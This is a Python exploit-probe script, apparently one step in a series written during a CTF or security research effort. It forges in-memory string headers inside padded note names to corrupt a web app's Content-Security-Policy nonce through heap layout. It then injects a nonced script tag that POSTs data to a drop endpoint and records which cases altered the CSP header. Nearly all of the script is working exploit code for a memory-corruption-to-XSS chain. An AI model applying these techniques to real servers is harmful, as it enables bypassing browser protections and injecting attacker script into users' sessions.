#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "84_midspan_nonce_header_control.json"
TEXT_OUT = ROOT / "84_midspan_nonce_header_control.out"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe80 = load("probe80", "80_csp_header_lifecycle_probe.py")
probe81 = load("probe81", "81_csp_header_offset_summary.py")


def zhdr(length: int, refcount: int = 1, type_info: int = 0x16, h: int = 0) -> bytes:
    return (
        refcount.to_bytes(4, "little", signed=False)
        + type_info.to_bytes(4, "little", signed=False)
        + h.to_bytes(8, "little", signed=False)
        + length.to_bytes(8, "little", signed=False)
    )


def prefix_for_escaped_len(target: int) -> bytes:
    # Use quotes for dense 6-byte expansion, then safe filler bytes.
    q, rem = divmod(target, 6)
    return b"'" * q + b"A" * rem


def header_at_offset40(header: bytes) -> bytes:
    # For raw length around 34, the next 64-byte chunk starts at escaped offset 40.
    name = prefix_for_escaped_len(40) + header
    return name + b"B" * max(0, 34 - len(name))


def value_at_offset56(header: bytes, value: bytes) -> bytes:
    # For raw length around 42, the observed next chunk starts at escaped offset 56.
    name = prefix_for_escaped_len(56) + header + value
    return name + b"C" * max(0, 42 - len(name))


def cases() -> list[tuple[str, bytes]]:
    return [
        ("control_q32", b"'" * 32),
        ("hdr_valid_len39", header_at_offset40(zhdr(39))),
        ("hdr_zero_len", header_at_offset40(zhdr(0))),
        ("hdr_len7", header_at_offset40(zhdr(7))),
        ("hdr_len80", header_at_offset40(zhdr(80))),
        ("hdr_type_zero", header_at_offset40(zhdr(39, type_info=0))),
        ("hdr_ref_zero", header_at_offset40(zhdr(39, refcount=0))),
        ("hdr_ascii_safe", header_at_offset40(b"ABCDEFGHabcdefgh" + (39).to_bytes(8, "little"))),
        ("val_shortnonce_len7", value_at_offset56(zhdr(7), b"COD3XSS")),
        ("val_shortnonce_len39", value_at_offset56(zhdr(39), b"COD3XSS")),
        ("val_empty_len0", value_at_offset56(zhdr(0), b"COD3XSS")),
        ("val_long_len80", value_at_offset56(zhdr(80), b"COD3XSS")),
    ]


def main() -> int:
    probe80.probe72.ensure_dist_and_image()
    compile_info = probe80.compile_preload()
    start_info = probe80.start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            carry = "<script nonce=\"COD3XSS\">fetch('/drop.php',{method:'POST',body:'codex84'})</script>"
            loc = probe80.create_note(name, b"", f"codex84-{idx}")
            offset = probe81.log_size()
            status, headers, body = probe80.req(loc + "&" + urllib.parse.urlencode({"carry": carry}), timeout=6)
            time.sleep(0.1)
            raw = probe81.log_from(offset)
            log_path = probe80.WORK / f"84_midspan_control_{label}.log"
            log_path.write_text(raw)
            events = probe81.parse_events(raw)
            summary = probe81.summarize_events(events, name)
            csp = headers.get("Content-Security-Policy", "")
            rows = []
            for e in events:
                text = e.get("text", "")
                block = e.get("block_parsed")
                if block and ("nonce-" in text or "Content-Security-Policy:" in text):
                    rows.append(
                        {
                            "seq": e["seq"],
                            "kind": e["kind"],
                            "block": e.get("block"),
                            "block_delta": block["block_delta"],
                            "ptr_delta": block["ptr_delta"],
                            "text": text[:160],
                        }
                    )
            results.append(
                {
                    "label": label,
                    "name_hex": name.hex(),
                    "name_len": len(name),
                    "escaped_len": probe81.escaped_len(name),
                    "write_end": summary["write_end_delta_est"],
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "csp": csp,
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
                    "csp_has_shortnonce": "nonce-COD3XSS" in csp,
                    "csp_has_data_directive": "script-src-elem data:" in csp,
                    "folio_allocs": summary["folio_allocs"],
                    "nonce_rows": rows[:20],
                    "log_path": str(log_path.relative_to(ROOT)),
                }
            )
    finally:
        probe80.stop_stack()

    interesting = [
        r for r in results
        if r["status"] != 200 or not r["normal_nonce"] or r["csp_has_shortnonce"] or r["csp_has_data_directive"]
    ]
    out = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "interesting_count": len(interesting),
        "interesting": interesting,
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(out, indent=2, sort_keys=True))
    lines = [
        "# midspan nonce header control",
        f"case_count={out['case_count']} status_counts={out['status_counts']} interesting_count={len(interesting)}",
    ]
    for r in results:
        lines.append(
            f"{r['label']}: status={r['status']} err={r['error']} normal_nonce={r['normal_nonce']} "
            f"short={r['csp_has_shortnonce']} data_dir={r['csp_has_data_directive']} "
            f"write_end={r['write_end']} folio={r['folio_allocs']} rows={r['nonce_rows'][:3]} log={r['log_path']}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
